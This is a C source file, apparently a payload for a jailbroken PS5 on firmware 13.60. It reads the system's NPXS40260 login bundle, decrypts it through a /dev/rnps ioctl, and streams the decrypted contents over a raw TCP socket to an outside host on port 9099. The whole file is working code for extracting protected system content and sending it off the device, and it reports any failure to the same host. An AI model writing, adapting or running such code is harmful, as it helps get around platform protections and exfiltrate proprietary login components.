// Export the real NPXS40260 RNPS login bundle for offline review.
// Decryption uses the console's documented verifyDecryptRnpsBundle ioctl.
#include <ps5/kernel.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>

struct rnps_decrypt_args {
    void *buffer;
    int size;
    int error;
};

static int send_all(int fd, const void *data, size_t size) {
    const uint8_t *p = data;
    while (size) {
        ssize_t sent = send(fd, p, size, 0);
        if (sent <= 0) return -1;
        p += sent;
        size -= (size_t)sent;
    }
    return 0;
}

static void report(const void *data, size_t size) {
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return;
    struct sockaddr_in peer;
    memset(&peer, 0, sizeof(peer));
    peer.sin_family = AF_INET;
    peer.sin_port = htons(9099);
    peer.sin_addr.s_addr = inet_addr("192.0.2.101");
    if (connect(fd, (struct sockaddr *)&peer, sizeof(peer)) == 0)
        (void)send_all(fd, data, size);
    close(fd);
}

int main(void) {
    if (((kernel_get_fw_version() >> 16) & 0xffffU) != 0x1360U) {
        static const char unsupported[] = "Freedom: unsupported firmware - 13.60 required\n";
        (void)write(STDERR_FILENO, unsupported, sizeof(unsupported) - 1);
        return 1;
    }
    static const char input[] = "/system_ex/rnps/apps/NPXS40260/application.ps.bundle";
    static const char failure[] = "NPXS40260 bundle unavailable or decryption failed\n";
    int fd = open(input, O_RDONLY, 0);
    if (fd < 0) { report(failure, sizeof(failure) - 1); return 2; }
    struct stat st;
    if (fstat(fd, &st) != 0 || st.st_size <= 0 || st.st_size > 32 * 1024 * 1024) {
        close(fd);
        report(failure, sizeof(failure) - 1);
        return 3;
    }
    size_t size = (size_t)st.st_size;
    uint8_t *buffer = malloc(size);
    if (!buffer || read(fd, buffer, size) != (ssize_t)size) {
        close(fd);
        free(buffer);
        report(failure, sizeof(failure) - 1);
        return 4;
    }
    close(fd);

    int rnps = open("/dev/rnps", O_RDWR);
    if (rnps < 0) {
        free(buffer);
        report(failure, sizeof(failure) - 1);
        return 5;
    }
    struct rnps_decrypt_args args = { buffer, (int)size, 0x800F1225 };
    int rc = ioctl(rnps, 0xC0105203, &args);
    close(rnps);
    if (rc != 0 || args.error != 0) {
        free(buffer);
        report(failure, sizeof(failure) - 1);
        return 6;
    }
    report(buffer, size);
    free(buffer);
    return 0;
}
